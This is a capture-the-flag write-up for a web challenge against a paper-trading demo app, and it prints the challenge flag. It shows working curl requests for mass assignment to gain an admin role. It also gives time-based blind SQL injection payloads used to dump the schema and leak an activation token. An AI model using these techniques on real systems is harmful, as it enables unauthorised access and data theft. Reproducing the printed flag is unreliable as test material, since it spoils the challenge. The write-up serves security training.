# Paper Trail — Web (250)

Vantage Markets is a small paper-trading demo — sign up, buy and sell. Everything you can do in the UI, you can also do with a slightly different request. Somewhere past the login wall is a settings page that isn't meant for people like you.

**Flag:** `bypass{f5b39799929fb13f268d5c13}`

## Recon

The target (`https://16.178.198.97:8446/`) is a Node/Express + MySQL app behind nginx. The landing page is a login/register form whose JavaScript revealed the API surface:

```
POST /api/register
POST /api/login
POST /api/activation-probe ← interesting
POST /api/logout
```

The login handler had a telling branch:

```js
if (r.status === 403 && data.error === 'account not active') {
  // "We check automatically in the background."
  setInterval(() => {
    fetch('/api/activation-probe', {
      method: 'POST',
      body: JSON.stringify({ username: body.username, probe: '1=1' })
    });
  }, 20000);
}
```

A client literally shipping `probe: '1=1'` is a giant finger pointing at SQL injection.

After registering a normal account, `/dashboard.html` exposed the rest:

```
GET /api/me → {username, role, balance}
GET /api/stocks, GET /api/positions, POST /api/positions/open|close
/settings.html, which for admins fetches GET /api/admin/flag:
```

```js
if (me.role === 'admin') {
  const flagData = await (await fetch('/api/admin/flag')).json();
  document.getElementById('s-flag').textContent = flagData.flag;
}
```

So the goal is concrete: get an admin session, then read `/api/admin/flag`.

## Step 1 — Mass assignment → admin (but inactive)

The "slightly different request" hint: the register form only sends `username`/`email`/`password`, but the endpoint happily accepts an extra field:

```bash
curl -sk .../api/register -H 'Content-Type: application/json' \
  -d '{"username":"pwn","email":"p@x.com","password":"Passw0rd!123","role":"admin"}'
# {"status":"registered","message":"Account created. Admin accounts require activation before first use."}
```

The message changed — we got `role=admin`, but admin accounts are created with `is_active = 0`, and login refuses them:

```
{"error":"account not active"}
```

So I needed to activate it.

## Step 2 — Time-based blind SQLi in activation-probe

The `probe` parameter is concatenated into a query in numeric context. Confirmed with timing:

```
probe = "1 AND SLEEP(3)"   → ~4.0s   (injected)
probe = "' AND SLEEP(3)-- " → ~1.0s   (string breakout fails → numeric context)
```

It responds `{"status":"ok"}` regardless of the data, and a self-referencing subquery (`(SELECT COUNT(*) FROM users) ... AND SLEEP(3)`) still slept — so it's a read-only SELECT, usable only as a blind-exfiltration oracle (it does not activate anything itself, which is why spamming `1=1` never worked).

I built a boolean oracle around it:

```
probe = 1 AND IF((<condition>), SLEEP(3), 0)
```

⚠️ The box was flaky — it kept dropping into 502 outages that poisoned timing reads. I hardened the oracle with a live canary + baseline differential: every measurement also timed a known-true SLEEP and a known-false branch, and only trusted the result when the canary actually fired and the baseline stayed fast. That killed both the false positives (latency spikes) and false negatives (outages).

Dumping the schema:

```
database()  → vantage
tables      → users, stocks, positions
users cols  → id, username, email, password_hash, role, is_active,
              activation_token, balance, created_at
```

`password_hash` is bcrypt (useless), but there's an `activation_token` column — that's the activation mechanism, and it's readable.

## Step 3 — Leak my own account's activation token

Extracted via binary-search over the blind oracle:

```sql
SELECT activation_token FROM users WHERE username='pwn'
```

```
→ 56d83ae8c412d58901b136600c38cd54   (32 hex chars)
```

## Step 4 — The hidden activate endpoint

Fuzzing routes, `POST /api/activate` stood out — it returned `{"activated":false}` instead of a 404 "Cannot POST". Feeding it the leaked token:

```bash
curl -sk .../api/activate -d '{"username":"pwn","token":"56d83ae8c412d58901b136600c38cd54"}'
# {"activated":true}
```

## Step 5 — Log in and grab the flag

```bash
curl -skc cj .../api/login -d '{"username":"pwn","password":"Passw0rd!123"}'
# {"status":"ok","role":"admin","username":"pwn"}

curl -skb cj .../api/admin/flag
# {"flag":"bypass{f5b39799929fb13f268d5c13}"}
```

```
bypass{f5b39799929fb13f268d5c13}
```
